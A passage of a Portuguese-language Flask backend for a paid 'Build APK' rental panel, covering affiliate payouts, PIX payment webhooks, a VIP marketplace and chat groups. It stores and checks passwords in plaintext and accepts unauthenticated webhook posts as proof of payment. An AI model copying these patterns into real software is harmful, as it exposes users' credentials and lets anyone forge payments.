    return jsonify({"success": True, "message": "Solicitação de saque enviada para análise administrativa!"})


@app.route('/affiliate/payouts', methods=['GET'])
def get_affiliate_payouts():
    """Retorna o histórico de saques e solicitações."""
    if 'username' not in session:
        return jsonify({"success": False, "message": "Login requerido"}), 401
        
    db = load_data()
    username = session['username']
    user = db["users"].get(username)
    if not user or is_user_expired(user):
        session.clear()
        return jsonify({"success": False, "message": "Login expirado"}), 401
        
    role = user.get('role', 'operator')
    team_id = user.get('team_id')
    withdrawals = db.get('withdrawals', [])
    
    # Se for owner, retorna tudo. Se for admin, de sua equipe. Senão, os próprios.
    if role == 'owner':
        filtered = withdrawals
    elif role == 'admin':
        team_users = {uname for uname, udata in db.get('users', {}).items() if udata.get('team_id') == team_id}
        filtered = [w for w in withdrawals if w.get('operator_username') in team_users]
    else:
        filtered = [w for w in withdrawals if w.get('operator_username') == username]
        
    # Ordena por data decrescente
    sorted_payouts = sorted(filtered, key=lambda w: w.get('created_at', ''), reverse=True)
    return jsonify({"success": True, "payouts": sorted_payouts})


@app.route('/admin/payouts/<payout_id>/status', methods=['POST'])
def update_withdrawal_status(payout_id):
    """Aprova ou rejeita solicitações de saque."""
    if 'username' not in session:
        return jsonify({"success": False, "message": "Login requerido"}), 401
        
    payload = request.json or {}
    new_status = _affiliate_safe_text(payload.get('status'), 30).lower()
    if new_status not in ('approved', 'rejected'):
        return jsonify({"success": False, "message": "Status de pagamento inválido"}), 400
        
    db = load_data()
    current_user = session['username']
    current = db["users"].get(current_user, {})
    role = current.get('role')
    if role not in ('owner', 'admin'):
        return jsonify({"success": False, "message": "Sem permissão"}), 403
        
    withdrawal = next((w for w in db.get('withdrawals', []) if w.get('id') == payout_id), None)
    if not withdrawal:
        return jsonify({"success": False, "message": "Solicitação não encontrada"}), 404
        
    if role == 'admin':
        operator = db.get('users', {}).get(withdrawal.get('operator_username'), {})
        if operator.get('team_id') != current.get('team_id'):
            return jsonify({"success": False, "message": "Sem permissão para esta solicitação"}), 403
            
    withdrawal['status'] = new_status
    withdrawal['admin_notes'] = _affiliate_safe_text(payload.get('admin_notes'), 300)
    withdrawal['updated_at'] = datetime.now().isoformat()
    
    save_data(db)
    action_lbl = "Aprovado (Pago)" if new_status == 'approved' else "Recusado"
    add_history(current_user, "Gerenciar Saque", f"Saque {payout_id} de {withdrawal.get('operator_username')} marcado como {action_lbl}")
    return jsonify({"success": True, "message": f"Solicitação de saque {action_lbl.lower()} com sucesso!"})


# ===== ALUGUEL DIRETO VIA BUILD APK =====

@app.route('/api/create-rental-pix', methods=['POST'])
def create_rental_pix():
    """Gera cobrança PIX de R$500/mês para aluguel do serviço diretamente no painel Build."""
    if 'username' not in session:
        return jsonify({"success": False, "message": "Login requerido"}), 401

    payload = request.json or {}
    username = session['username']
    cpf = _affiliate_safe_text(payload.get('cpf', ''), 20)
    clean_cpf = ''.join(filter(str.isdigit, cpf or ''))
    if not clean_cpf or len(clean_cpf) not in (11, 14):
        return jsonify({"success": False, "message": "Informe um CPF ou CNPJ válido (apenas números, 11 ou 14 dígitos)."}), 400

    RENTAL_AMOUNT = 500.00
    description = f"Aluguel 30d - {username}"

    postback_url = f"{request.host_url.rstrip('/')}/webhook/pixgate-rental"
    pix_response = create_pix_charge(
        amount=RENTAL_AMOUNT,
        cpf=clean_cpf,
        name=username,
        description=description,
        postback_url=postback_url
    )

    db = load_data()

    if pix_response and pix_response.get('pix'):
        # Salva order de aluguel no banco
        rental_order = {
            "id": f"RENT-{username}-{int(datetime.now().timestamp())}",
            "type": "rental",
            "username": username,
            "amount": RENTAL_AMOUNT,
            "pix_code": pix_response.get('pix'),
            "pix_qr_image": pix_response.get('qrcode') or pix_response.get('qr_code_image') or "",
            "pix_transaction_id": pix_response.get('id') or pix_response.get('transaction_id') or "",
            "status": "pending",
            "created_at": datetime.now().isoformat(),
            "updated_at": datetime.now().isoformat(),
        }
        db.setdefault('rental_orders', []).append(rental_order)
        save_data(db)
        notify_admin(f"💰 Nova cobrança de aluguel gerada!\n\nUsuário: {username}\nValor: R$ {RENTAL_AMOUNT:.2f}\nID: {rental_order['pix_transaction_id']}")

        return jsonify({
            "success": True,
            "method": "pix_gateway",
            "pix_code": pix_response.get('pix'),
            "pix_qr_image": pix_response.get('qrcode') or pix_response.get('qr_code_image') or "",
            "transaction_id": rental_order['pix_transaction_id'],
            "amount": RENTAL_AMOUNT,
            "message": "PIX gerado com sucesso. Pague e aguarde a confirmação automática."
        })
    else:
        # Fallback: PIX estático local
        pix_code = generate_static_pix_payload(OWNER_PIX_KEY, RENTAL_AMOUNT, f"Aluguel {username}")
        rental_order = {
            "id": f"RENT-{username}-{int(datetime.now().timestamp())}",
            "type": "rental",
            "username": username,
            "amount": RENTAL_AMOUNT,
            "pix_code": pix_code,
            "pix_qr_image": "",
            "pix_transaction_id": "",
            "status": "pending_manual",
            "created_at": datetime.now().isoformat(),
            "updated_at": datetime.now().isoformat(),
        }
        db.setdefault('rental_orders', []).append(rental_order)
        save_data(db)
        notify_admin(f"💰 Aluguel (PIX Manual) gerado!\n\nUsuário: {username}\nValor: R$ {RENTAL_AMOUNT:.2f}\nChave PIX: {OWNER_PIX_KEY}")

        return jsonify({
            "success": True,
            "method": "pix_manual",
            "pix_code": pix_code,
            "pix_qr_image": "",
            "transaction_id": "",
            "amount": RENTAL_AMOUNT,
            "message": "PIX gerado. Pague e entre em contato no suporte para confirmar."
        })


@app.route('/api/check-rental-status', methods=['GET'])
def check_rental_status():
    """Verifica se existe um aluguel pendente ou ativo para o usuário logado."""
    if 'username' not in session:
        return jsonify({"success": False}), 401
    username = session['username']
    db = load_data()
    orders = [o for o in db.get('rental_orders', []) if o.get('username') == username]
    if not orders:
        return jsonify({"success": True, "has_pending": False, "pix_code": None, "pix_qr_image": None})
    latest = sorted(orders, key=lambda x: x.get('created_at', ''), reverse=True)[0]
    return jsonify({
        "success": True,
        "has_pending": latest.get('status') in ('pending', 'pending_manual'),
        "pix_code": latest.get('pix_code'),
        "pix_qr_image": latest.get('pix_qr_image'),
        "transaction_id": latest.get('pix_transaction_id'),
        "amount": latest.get('amount'),
        "status": latest.get('status'),
        "created_at": latest.get('created_at'),
    })


@app.route('/webhook/pixgate-rental', methods=['POST'])
def pixgate_rental_webhook():
    """Webhook específico para confirmar pagamento de aluguel e renovar acesso automaticamente."""
    payload = request.json or {}
    print(f"Postback PIX Rental: {payload}")
    event = payload.get("event")
    status = payload.get("status")
    transaction_id = payload.get("transaction_id") or payload.get("id")

    if event == "transaction.paid" or status == "PAID":
        db = load_data()
        rental_order = next(
            (o for o in db.get('rental_orders', []) if o.get('pix_transaction_id') == transaction_id),
            None
        )
        if not rental_order:
            return jsonify({"success": False, "message": "Ordem não encontrada"}), 404
        if rental_order.get('status') == 'approved':
            return jsonify({"success": True, "message": "Já aprovado"}), 200

        now = datetime.now()
        rental_order['status'] = 'approved'
        rental_order['approved_at'] = now.isoformat()
        rental_order['updated_at'] = now.isoformat()

        # Renovar/estender acesso do usuário por 30 dias
        target_username = rental_order.get('username')
        user = db.get('users', {}).get(target_username)
        if user:
            try:
                current_exp = datetime.fromisoformat(user.get('expiration', now.isoformat()))
                base = max(current_exp, now)
            except Exception:
                base = now
            new_exp = base + timedelta(days=30)
            user['expiration'] = new_exp.isoformat()
            user['is_vip'] = True
            user['updated_at'] = now.isoformat()

        save_data(db)
        add_history(target_username, "Aluguel Renovado", f"Acesso renovado por 30 dias via PIX (R$ {rental_order.get('amount', 500):.2f})")
        notify_admin(f"✅ Aluguel confirmado!\n\nUsuário: {target_username}\nValor: R$ {rental_order.get('amount', 500):.2f}\nNova expiração: {new_exp.strftime('%d/%m/%Y')}")

    return jsonify({"success": True}), 200


# ===== MARKETPLACE DE RECURSOS VIP =====

@app.route('/marketplace/data', methods=['GET'])
def get_marketplace_data():
    if 'username' not in session:
        return jsonify({"success": False, "message": "Login requerido"}), 401
    
    db = load_data()
    username = session['username']
    user = db["users"].get(username)
    if not user or is_user_expired(user):
        session.clear()
        return jsonify({"success": False, "message": "Login expirado"}), 401
        
    role = user.get('role', 'operator')
    team_id = user.get('team_id')
    
    # Calcular saldo de afiliados
    all_referrals = db.get('referrals', [])
    approved_commission = sum(
        _safe_float(r.get('commission_amount'), 0.0)
        for r in all_referrals
        if r.get('operator_username') == username and r.get('status') == 'approved'
    )
    
    all_withdrawals = db.get('withdrawals', [])
    withdrawn_amount = sum(
        _safe_float(w.get('amount'), 0.0)
        for w in all_withdrawals
        if w.get('operator_username') == username and w.get('status') in ('pending', 'approved')
    )
    
    available = round(approved_commission - withdrawn_amount, 2)
    
    unlocked_addons = user.get('unlocked_addons', [])
    
    # Carregar produtos dinamicamente do banco de dados
    products = load_marketplace_products(db)
    
    all_orders = db.get('marketplace_orders', [])
    my_orders = [o for o in all_orders if o.get('username') == username]
    
    admin_orders = []
    if role in ('admin', 'owner'):
        if role == 'owner':
            admin_orders = all_orders
        else:
            team_users = {uname for uname, udata in db.get('users', {}).items() if udata.get('team_id') == team_id}
            admin_orders = [o for o in all_orders if o.get('username') in team_users]
            
    my_orders = sorted(my_orders, key=lambda o: o.get('created_at', ''), reverse=True)
    admin_orders = sorted(admin_orders, key=lambda o: o.get('created_at', ''), reverse=True)
    
    return jsonify({
        "success": True,
        "products": products,
        "balance": available,
        "unlocked_addons": unlocked_addons,
        "my_orders": my_orders,
        "admin_orders": admin_orders,
        "owner_pix_key": OWNER_PIX_KEY
    })

@app.route('/marketplace/purchase', methods=['POST'])
def purchase_marketplace_product():
    if 'username' not in session:
        return jsonify({"success": False, "message": "Login requerido"}), 401
        
    db = load_data()
    username = session['username']
    user = db["users"].get(username)
    if not user or is_user_expired(user):
        session.clear()
        return jsonify({"success": False, "message": "Login expirado"}), 401
        
    payload = request.json or {}
    product_id = payload.get('product_id')
    payment_method = payload.get('payment_method')
    
    products = load_marketplace_products(db)
    product = next((p for p in products if p['id'] == product_id), None)
    if not product:
        return jsonify({"success": False, "message": "Produto não encontrado"}), 404
        
    price = product['price']
    product_name = product['name']
    
    unlocked_addons = user.setdefault('unlocked_addons', [])
    if product_id in unlocked_addons:
        return jsonify({"success": False, "message": "Você já possui este recurso ativo!"}), 400
        
    if payment_method == 'balance':
        # Calcular saldo de indicações
        all_referrals = db.get('referrals', [])
        approved_commission = sum(
            _safe_float(r.get('commission_amount'), 0.0)
            for r in all_referrals
            if r.get('operator_username') == username and r.get('status') == 'approved'
        )
        
        all_withdrawals = db.get('withdrawals', [])
        withdrawn_amount = sum(
            _safe_float(w.get('amount'), 0.0)
            for w in all_withdrawals
            if w.get('operator_username') == username and w.get('status') in ('pending', 'approved')
        )
        
        available = round(approved_commission - withdrawn_amount, 2)
        
        if price > available:
            return jsonify({"success": False, "message": f"Saldo insuficiente. Requerido: R$ {price:.2f} | Disponível: R$ {available:.2f}"}), 400
            
        import uuid
        deduction_request = {
            "id": str(uuid.uuid4()),
            "operator_username": username,
            "amount": price,
            "pix_key": "SALDO MARKETPLACE",
            "status": "approved",
            "notes": f"Compra do recurso VIP: {product_name}",
            "admin_notes": "Aprovado via saldo de indicação automaticamente",
            "created_at": datetime.now().isoformat(),
            "updated_at": datetime.now().isoformat()
        }
        db.setdefault('withdrawals', []).append(deduction_request)
        
        user['unlocked_addons'].append(product_id)
        save_data(db)
        
        add_history(username, "Compra Marketplace", f"Recurso '{product_name}' ativado usando saldo de indicações (R$ {price:.2f})")
        notify_admin(f"🛍️ Compra no Marketplace!\n\nUsuário: {username}\nRecurso: {product_name}\nValor: R$ {price:.2f}\nDebitado automaticamente do saldo.")
        
        return jsonify({"success": True, "message": f"Recurso '{product_name}' ativado com sucesso!"})
        
    elif payment_method == 'pix':
        # Tentar gerar cobrança PIX pelo gateway integrado Pixagate
        postback_url = f"{request.host_url.rstrip('/')}/webhook/pixgate"
        pix_response = create_pix_charge(
            amount=price,
            cpf="000.000.000-00",
            name=username,
            description=f"Mkt {product_id[:20]}",
            postback_url=postback_url
        )
        
        is_manual = False
        pix_transaction_id = None
        if not pix_response or 'pix' not in pix_response:
            pix_code = generate_static_pix_payload(OWNER_PIX_KEY, price, f"Mkt {product_id[:15]}")
            is_manual = True
        else:
            pix_code = pix_response.get('pix')
            pix_transaction_id = pix_response.get('id')
            
        import uuid
        order = {
            "id": str(uuid.uuid4()),
            "username": username,
            "product_id": product_id,
            "product_name": product_name,
            "amount": price,
            "status": "pending",
            "pix_code": pix_code,
            "pix_transaction_id": pix_transaction_id,
            "payment_method": "pix_manual" if is_manual else "pix_gateway",
            "created_at": datetime.now().isoformat(),
            "updated_at": None
        }
        db.setdefault('marketplace_orders', []).append(order)
        save_data(db)
        
        add_history(username, "Pedido Marketplace", f"Pedido do recurso '{product_name}' via PIX (R$ {price:.2f})")
        notify_admin(f"🛒 Novo Pedido no Marketplace (PIX)!\n\nUsuário: {username}\nRecurso: {product_name}\nValor: R$ {price:.2f}\nAguardando ativação administrativa.")
        
        return jsonify({
            "success": True,
            "message": "Pedido criado! Efetue o pagamento PIX para liberação.",
            "pix_code": pix_code,
            "order_id": order['id']
        })
    else:
        return jsonify({"success": False, "message": "Método de pagamento inválido"}), 400

@app.route('/admin/marketplace/orders/<order_id>/status', methods=['POST'])
def update_marketplace_order_status(order_id):
    if 'username' not in session:
        return jsonify({"success": False, "message": "Login requerido"}), 401
        
    db = load_data()
    current_user = session['username']
    current = db["users"].get(current_user, {})
    role = current.get('role')
    if role not in ('owner', 'admin'):
        return jsonify({"success": False, "message": "Sem permissão"}), 403
        
    payload = request.json or {}
    new_status = _affiliate_safe_text(payload.get('status'), 30).lower()
    if new_status not in ('approved', 'rejected'):
        return jsonify({"success": False, "message": "Status inválido"}), 400
        
    orders = db.setdefault('marketplace_orders', [])
    order = next((o for o in orders if o.get('id') == order_id), None)
    if not order:
        return jsonify({"success": False, "message": "Pedido não encontrado"}), 404
        
    if role == 'admin':
        operator = db.get('users', {}).get(order.get('username'), {})
        if operator.get('team_id') != current.get('team_id'):
            return jsonify({"success": False, "message": "Sem permissão para este pedido"}), 403
            
    order['status'] = new_status
    order['updated_at'] = datetime.now().isoformat()
    
    target_username = order.get('username')
    product_id = order.get('product_id')
    product_name = order.get('product_name')
    price = order.get('amount')
    
    if new_status == 'approved':
        target_user = db.get('users', {}).get(target_username)
        if target_user:
            unlocked = target_user.setdefault('unlocked_addons', [])
            if product_id not in unlocked:
                unlocked.append(product_id)
        
        add_history(current_user, "Aprovar Marketplace", f"Aprovou pedido {order_id} de '{product_name}' para {target_username}")
        add_history(target_username, "Compra Ativada", f"Recurso '{product_name}' ativado pelo administrador")
    else:
        add_history(current_user, "Rejeitar Marketplace", f"Rejeitou pedido {order_id} de '{product_name}' para {target_username}")
        
    save_data(db)
    action_lbl = "Aprovado" if new_status == 'approved' else "Rejeitado"
    return jsonify({"success": True, "message": f"Pedido {action_lbl.lower()} com sucesso!"})

@app.route('/admin/marketplace/products', methods=['POST'])
def admin_create_marketplace_product():
    if 'username' not in session:
        return jsonify({"success": False, "message": "Login requerido"}), 401
    db = load_data()
    current_user = session['username']
    current = db["users"].get(current_user, {})
    if current.get('role') not in ('owner', 'admin'):
        return jsonify({"success": False, "message": "Sem permissão"}), 403
        
    payload = request.json or {}
    name = _affiliate_safe_text(payload.get('name'), 150)
    description = _affiliate_safe_text(payload.get('description'), 500)
    category = _affiliate_safe_text(payload.get('category'), 50)
    price = _safe_float(payload.get('price'), 0.0, minimum=0.0)
    icon = _affiliate_safe_text(payload.get('icon'), 100) or 'fas fa-box'
    
    if not name or price <= 0:
        return jsonify({"success": False, "message": "Dados do produto inválidos"}), 400
        
    products = load_marketplace_products(db)
    import uuid
    product_id = "prod_" + str(uuid.uuid4())[:8]
    
    new_product = {
        "id": product_id,
        "name": name,
        "description": description,
        "price": price,
        "icon": icon,
        "category": category
    }
    products.append(new_product)
    db["marketplace_products"] = products
    save_data(db)
    
    add_history(current_user, "Criar Produto Mkt", f"Criou produto '{name}' no valor de R$ {price:.2f}")
    return jsonify({"success": True, "message": "Produto criado com sucesso no Marketplace!", "product": new_product})

@app.route('/admin/marketplace/products/<product_id>', methods=['PUT', 'POST'])
def admin_update_marketplace_product(product_id):
    if 'username' not in session:
        return jsonify({"success": False, "message": "Login requerido"}), 401
    db = load_data()
    current_user = session['username']
    current = db["users"].get(current_user, {})
    if current.get('role') not in ('owner', 'admin'):
        return jsonify({"success": False, "message": "Sem permissão"}), 403
        
    payload = request.json or {}
    products = load_marketplace_products(db)
    product = next((p for p in products if p['id'] == product_id), None)
    if not product:
        return jsonify({"success": False, "message": "Produto não encontrado"}), 404
        
    name = _affiliate_safe_text(payload.get('name'), 150)
    description = _affiliate_safe_text(payload.get('description'), 500)
    category = _affiliate_safe_text(payload.get('category'), 50)
    price = _safe_float(payload.get('price'), 0.0, minimum=0.0)
    icon = _affiliate_safe_text(payload.get('icon'), 100)
    
    if name: product['name'] = name
    if description is not None: product['description'] = description
    if category: product['category'] = category
    if price > 0: product['price'] = price
    if icon: product['icon'] = icon
    
    db["marketplace_products"] = products
    save_data(db)
    
    add_history(current_user, "Editar Produto Mkt", f"Editou produto '{product['name']}' no Marketplace")
    return jsonify({"success": True, "message": "Produto atualizado com sucesso!"})

@app.route('/admin/marketplace/products/<product_id>', methods=['DELETE'])
@app.route('/admin/marketplace/products/<product_id>/delete', methods=['POST'])
def admin_delete_marketplace_product(product_id):
    if 'username' not in session:
        return jsonify({"success": False, "message": "Login requerido"}), 401
    db = load_data()
    current_user = session['username']
    current = db["users"].get(current_user, {})
    if current.get('role') not in ('owner', 'admin'):
        return jsonify({"success": False, "message": "Sem permissão"}), 403
        
    products = load_marketplace_products(db)
    product = next((p for p in products if p['id'] == product_id), None)
    if not product:
        return jsonify({"success": False, "message": "Produto não encontrado"}), 404
        
    products = [p for p in products if p['id'] != product_id]
    db["marketplace_products"] = products
    save_data(db)
    
    add_history(current_user, "Deletar Produto Mkt", f"Removeu produto '{product['name']}' do Marketplace")
    return jsonify({"success": True, "message": "Produto removido com sucesso!"})


# ===== ROTAS DE CHAT =====

CHAT_IMAGES_DIR = get_safe_path('chat_images')
ALLOWED_IMAGE_EXTENSIONS = {'png', 'jpg', 'jpeg', 'gif', 'webp'}

def allowed_image(filename):
    return '.' in filename and filename.rsplit('.', 1)[1].lower() in ALLOWED_IMAGE_EXTENSIONS

@app.route('/chat/send', methods=['POST'])
def send_chat_message():
    """Envia uma mensagem de texto no chat."""
    if 'username' not in session:
        return jsonify({"success": False, "message": "Login requerido"}), 401
    
    data = request.json
    message_text = data.get('message', '').strip()
    
    if not message_text:
        return jsonify({"success": False, "message": "Mensagem vazia"}), 400
    
    db = load_data()
    username = session['username']
    role = db["users"].get(username, {}).get('role', 'operator')
    
    chat_message = {
        "id": str(uuid.uuid4()),
        "username": username,
        "role": role,
        "message": message_text,
        "type": "text",
        "timestamp": datetime.now().isoformat(),
        "date_display": datetime.now().strftime("%d/%m/%Y %H:%M:%S")
    }
    
    if "chat_messages" not in db:
        db["chat_messages"] = []
    
    db["chat_messages"].append(chat_message)
    db["chat_messages"] = db["chat_messages"][-1000:]
    save_data(db)
    
    return jsonify({"success": True, "message": chat_message})


@app.route('/chat/send-image', methods=['POST'])
def send_chat_image():
    """Envia uma imagem no chat."""
    if 'username' not in session:
        return jsonify({"success": False, "message": "Login requerido"}), 401
    
    image_file = request.files.get('image')
    if not image_file or not image_file.filename:
        return jsonify({"success": False, "message": "Nenhuma imagem enviada"}), 400
    
    if not allowed_image(image_file.filename):
        return jsonify({"success": False, "message": "Formato de imagem inválido. Use PNG, JPG, GIF ou WEBP."}), 400
    
    db = load_data()
    username = session['username']
    role = db["users"].get(username, {}).get('role', 'operator')
    
    ext = image_file.filename.rsplit('.', 1)[1].lower()
    image_filename = f"chat_{uuid.uuid4().hex}.{ext}"
    image_path = os.path.join(CHAT_IMAGES_DIR, image_filename)
    image_file.save(image_path)
    
    chat_message = {
        "id": str(uuid.uuid4()),
        "username": username,
        "role": role,
        "message": "",
        "type": "image",
        "image_url": f"/chat/image/{image_filename}",
        "timestamp": datetime.now().isoformat(),
        "date_display": datetime.now().strftime("%d/%m/%Y %H:%M:%S")
    }
    
    if "chat_messages" not in db:
        db["chat_messages"] = []
    
    db["chat_messages"].append(chat_message)
    db["chat_messages"] = db["chat_messages"][-1000:]
    save_data(db)
    
    return jsonify({"success": True, "message": chat_message})


@app.route('/chat/image/<filename>')
def serve_chat_image(filename):
    """Serve uma imagem do chat."""
    if 'username' not in session:
        return jsonify({"error": "Login requerido"}), 401
    safe_filename = secure_filename(filename)
    image_path = os.path.join(CHAT_IMAGES_DIR, safe_filename)
    if not os.path.exists(image_path):
        return jsonify({"error": "Imagem não encontrada"}), 404
    return send_file(image_path)


@app.route('/chat/messages')
def get_chat_messages():
    """Recupera todas as mensagens de chat."""
    if 'username' not in session:
        return jsonify([]), 401
    
    db = load_data()
    messages = db.get("chat_messages", [])
    return jsonify(messages)


@app.route('/me')
def get_current_user():
    """Retorna informações do usuário atual."""
    if 'username' not in session:
        return jsonify({"logged_in": False}), 401
    
    db = load_data()
    user = db["users"].get(session['username'], {})
    
    if is_user_expired(user):
        session.clear()
        return jsonify({"logged_in": False, "status": "inactive"}), 401
    
    return jsonify({
        "logged_in": True,
        "username": session['username'],
        "role": user.get('role', 'operator'),
        "status": user.get('status', 'active'),
        "expires_at": user.get('expires_at'),
        "site_settings": normalize_site_settings(user.get('site_settings')),
        "is_vip": is_user_vip(user)
    })


# ===== ROTAS DE CONFIGURAÇÕES DO SITE POR USUÁRIO =====

@app.route('/user/site-settings', methods=['GET'])
def get_user_site_settings():
    """Retorna as preferências individuais do painel para o usuário logado."""
    if 'username' not in session:
        return jsonify({"success": False, "message": "Login requerido"}), 401
    db = load_data()
    username = session['username']
    user = db["users"].get(username, {})
    settings = normalize_site_settings(user.get("site_settings"))
    return jsonify({"success": True, "settings": settings})

@app.route('/user/site-settings', methods=['POST'])
def update_user_site_settings():
    """Atualiza cor, idioma e preferências visuais apenas do usuário logado."""
    if 'username' not in session:
        return jsonify({"success": False, "message": "Login requerido"}), 401
    payload = request.json or {}
    db = load_data()
    username = session['username']
    if username not in db["users"]:
        return jsonify({"success": False, "message": "Usuário não encontrado"}), 404
    current = db["users"][username].get("site_settings", {})
    incoming = dict(current) if isinstance(current, dict) else {}
    for key in ("site_color", "site_language", "compact_mode"):
        if key in payload:
            incoming[key] = payload.get(key)
    settings = normalize_site_settings(incoming)
    db["users"][username]["site_settings"] = settings
    save_data(db)
    add_history(username, "Configurações", f"Atualizou preferências do site | Idioma: {settings['site_language']} | Cor: {settings['site_color']}")
    return jsonify({"success": True, "settings": settings})

@app.route('/user/change-password', methods=['POST'])
def change_own_password():
    """Permite que o usuário autenticado altere a própria senha com validação da senha atual."""
    if 'username' not in session:
        return jsonify({"success": False, "message": "Login requerido"}), 401

    payload = request.json or {}
    current_password = str(payload.get('current_password') or '')
    new_password = str(payload.get('new_password') or '')
    confirm_password = str(payload.get('confirm_password') or '')

    if not current_password or not new_password or not confirm_password:
        return jsonify({"success": False, "message": "Preencha todos os campos"}), 400
    if new_password != confirm_password:
        return jsonify({"success": False, "message": "A nova senha e a confirmação não conferem"}), 400
    if len(new_password) < 4:
        return jsonify({"success": False, "message": "A nova senha deve ter pelo menos 4 caracteres"}), 400
    if len(new_password) > 128:
        return jsonify({"success": False, "message": "A nova senha é muito longa"}), 400
    if new_password == current_password:
        return jsonify({"success": False, "message": "A nova senha precisa ser diferente da senha atual"}), 400

    db = load_data()
    username = session['username']
    user = db.get('users', {}).get(username)
    if not user:
        session.clear()
        return jsonify({"success": False, "message": "Usuário não encontrado"}), 404
    if is_user_expired(user):
        session.clear()
        return jsonify({"success": False, "message": "Login expirado"}), 401
    if user.get('password') != current_password:
        return jsonify({"success": False, "message": "Senha atual incorreta"}), 403

    user['password'] = new_password
    save_data(db)
    add_history(username, "Alterar Senha", "Senha do próprio perfil atualizada")
    return jsonify({"success": True, "message": "Senha alterada com sucesso"})


# ===== ROTAS DE GRUPOS PRIVADOS =====

@app.route('/chat/groups/list')
def list_chat_groups():
    """Lista todos os grupos que o usuário tem acesso."""
    if 'username' not in session:
        return jsonify([]), 401
    
    db = load_data()
    username = session['username']
    user_groups = []
    
    for group_id, group_data in db.get('chat_groups', {}).items():
        if username in group_data.get('members', []) or username == group_data.get('creator'):
            user_groups.append({
                "id": group_id,
                "name": group_data.get('name'),
                "creator": group_data.get('creator'),
                "members_count": len(group_data.get('members', [])),
                "created_at": group_data.get('created_at')
            })
    
    return jsonify(user_groups)


@app.route('/chat/groups/create', methods=['POST'])
def create_chat_group():
    """Cria um novo grupo privado com senha opcional e imagem."""
    if 'username' not in session:
        return jsonify({"success": False, "message": "Login requerido"}), 401
    
    group_name = request.form.get('name', '').strip()
    password = request.form.get('password', '').strip()
    group_image = request.files.get('image')
    
    if not group_name:
        return jsonify({"success": False, "message": "Nome do grupo vazio"}), 400
    
    db = load_data()
    username = session['username']
    group_id = str(uuid.uuid4())
    
    group_image_url = None
    if group_image and group_image.filename:
        if allowed_image(group_image.filename):
            ext = group_image.filename.rsplit('.', 1)[1].lower()
            image_filename = f"group_icon_{group_id}.{ext}"
            image_path = os.path.join(CHAT_IMAGES_DIR, image_filename)
            group_image.save(image_path)
            group_image_url = f"/chat/image/{image_filename}"
    
    db['chat_groups'][group_id] = {
        "name": group_name,
        "password": password,
        "creator": username,
        "members": [username],
        "messages": [],
        "image_url": group_image_url,
        "created_at": datetime.now().strftime("%d/%m/%Y %H:%M")
    }
    
    save_data(db)
    return jsonify({"success": True, "group_id": group_id})

@app.route('/chat/groups/<group_id>/join', methods=['POST'])
def join_chat_group(group_id):
    """Entra em um grupo validando a senha."""
    if 'username' not in session:
        return jsonify({"success": False, "message": "Login requerido"}), 401
    
    data = request.json
    password = data.get('password', '').strip()
    
    db = load_data()
    username = session['username']
    group = db.get('chat_groups', {}).get(group_id)
    
    if not group:
        return jsonify({"success": False, "message": "Grupo não encontrado"}), 404
    
    if username in group.get('members', []) or username == group.get('creator'):
        return jsonify({"success": True})
    
    group_password = group.get('password', '')
    if group_password and password != group_password:
        return jsonify({"success": False, "message": "Senha incorreta"}), 403
    
    if username not in group['members']:
        group['members'].append(username)
        save_data(db)
        
    return jsonify({"success": True})
@app.route('/chat/groups/<group_id>/messages')
def get_group_messages(group_id):
    """Recupera mensagens de um grupo privado."""
    if 'username' not in session:
        return jsonify([]), 401
    
    db = load_data()
    username = session['username']
    group = db.get('chat_groups', {}).get(group_id)
    
    if not group:
        return jsonify({"error": "Grupo não encontrado"}), 404
    
    if username not in group.get('members', []) and username != group.get('creator'):
        return jsonify({"error": "Acesso negado"}), 403
    
    return jsonify(group.get('messages', []))


@app.route('/chat/groups/<group_id>/send', methods=['POST'])
def send_group_message(group_id):
    """Envia uma mensagem para um grupo privado."""
    if 'username' not in session:
        return jsonify({"success": False, "message": "Login requerido"}), 401
    
    db = load_data()
    username = session['username']
    group = db.get('chat_groups', {}).get(group_id)
    
    if not group:
        return jsonify({"success": False, "message": "Grupo não encontrado"}), 404
    
    if username not in group.get('members', []) and username != group.get('creator'):
        return jsonify({"success": False, "message": "Acesso negado"}), 403
    
    data = request.json
    message_text = data.get('message', '').strip()
    
    if not message_text:
        return jsonify({"success": False, "message": "Mensagem vazia"}), 400
    
    role = db["users"].get(username, {}).get('role', 'operator')
    
    group_message = {
        "id": str(uuid.uuid4()),
        "username": username,
        "role": role,
        "message": message_text,
        "type": "text",
        "timestamp": datetime.now().isoformat(),
        "date_display": datetime.now().strftime("%d/%m/%Y %H:%M:%S")
    }
    
    group['messages'].append(group_message)
    group['messages'] = group['messages'][-500:]
    save_data(db)
    
    return jsonify({"success": True, "message": group_message})


@app.route('/chat/groups/<group_id>/send-image', methods=['POST'])
def send_group_image(group_id):
    """Envia uma imagem para um grupo privado."""
    if 'username' not in session:
        return jsonify({"success": False, "message": "Login requerido"}), 401
    
    image_file = request.files.get('image')
    if not image_file or not image_file.filename:
        return jsonify({"success": False, "message": "Nenhuma imagem enviada"}), 400
    
    if not allowed_image(image_file.filename):
        return jsonify({"success": False, "message": "Formato de imagem inválido. Use PNG, JPG, GIF ou WEBP."}), 400
    
    db = load_data()
    username = session['username']
    group = db.get('chat_groups', {}).get(group_id)
    
    if not group:
        return jsonify({"success": False, "message": "Grupo não encontrado"}), 404
    
    if username not in group.get('members', []) and username != group.get('creator'):
        return jsonify({"success": False, "message": "Acesso negado"}), 403
    
    role = db["users"].get(username, {}).get('role', 'operator')
    
    ext = image_file.filename.rsplit('.', 1)[1].lower()
    image_filename = f"group_{group_id}_{uuid.uuid4().hex}.{ext}"
    image_path = os.path.join(CHAT_IMAGES_DIR, image_filename)
    image_file.save(image_path)
    
    group_message = {
        "id": str(uuid.uuid4()),
        "username": username,
        "role": role,
        "message": "",
        "type": "image",
        "image_url": f"/chat/image/{image_filename}",
        "timestamp": datetime.now().isoformat(),
        "date_display": datetime.now().strftime("%d/%m/%Y %H:%M:%S")
    }
    
    group['messages'].append(group_message)
    group['messages'] = group['messages'][-500:]
    save_data(db)
    
    return jsonify({"success": True, "message": group_message})


@app.route('/chat/groups/<group_id>/add-member', methods=['POST'])
def add_group_member(group_id):
    """Adiciona um membro a um grupo."""
    if 'username' not in session:
        return jsonify({"success": False, "message": "Login requerido"}), 401
    
    db = load_data()
    username = session['username']
    group = db.get('chat_groups', {}).get(group_id)
    
    if not group:
        return jsonify({"success": False, "message": "Grupo não encontrado"}), 404
    
    if username != group.get('creator'):
        return jsonify({"success": False, "message": "Apenas o criador pode adicionar membros"}), 403
    
    data = request.json
    new_member = data.get('username')
    
    if not new_member or new_member not in db['users']:
